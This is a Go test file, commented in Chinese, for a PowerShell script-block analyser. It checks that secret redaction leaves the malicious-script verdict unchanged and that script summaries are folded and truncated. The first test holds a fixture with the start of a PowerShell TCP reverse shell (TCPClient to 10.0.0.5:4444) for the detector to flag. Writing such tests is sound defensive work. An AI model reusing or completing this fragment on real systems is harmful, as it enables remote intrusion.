// 报告照样显示「已执行」，只是什么都查不出来。
func TestPSRedactDoesNotAffectVerdict(t *testing.T) {
	// 这段脚本的恶意特征（TCP 反弹）就藏在一个名字含 token 的赋值语句里。
	script := `$apiToken = 'abc123'
$client = New-Object System.Net.Sockets.TCPClient('10.0.0.5',4444)
$password = 'p@ss'`
	score, reasons := psScriptBlockVerdict(script, true, false)
	if score == 0 {
		t.Fatalf("原文判定失效")
	}
	// 对已遮蔽文本再判一次，结果必须一致——说明判定读的是原文。
	rScore, _ := psScriptBlockVerdict(psRedactSecrets(script), true, false)
	if rScore != score {
		t.Errorf("遮蔽改变了判定结果（%d → %d）", score, rScore)
	}
	if !strings.Contains(strings.Join(reasons, " "), "TCP") {
		t.Errorf("理由 %v 未含 TCP 反弹", reasons)
	}
}

func TestPSScriptSummaryFoldsWhitespace(t *testing.T) {
	// 折叠换行是为了让一行能看出脚本结构；报告表格里一个带裸换行的字段会撑破布局。
	got := psScriptSummary("line1\r\n\tline2   line3\n\n  line4", 100)
	if strings.ContainsAny(got, "\r\n\t") {
		t.Errorf("摘要含裸换行/制表符：%q", got)
	}
	if got != "line1 line2 line3 line4" {
		t.Errorf("= %q", got)
	}
	// 超长时必须截断并留出省略标记，让人知道后面还有内容。
	long := psScriptSummary(strings.Repeat("abcde ", 100), 20)
	if len([]rune(long)) > 21 || !strings.HasSuffix(long, "…") {
		t.Errorf("截断结果 = %q", long)
	}
}
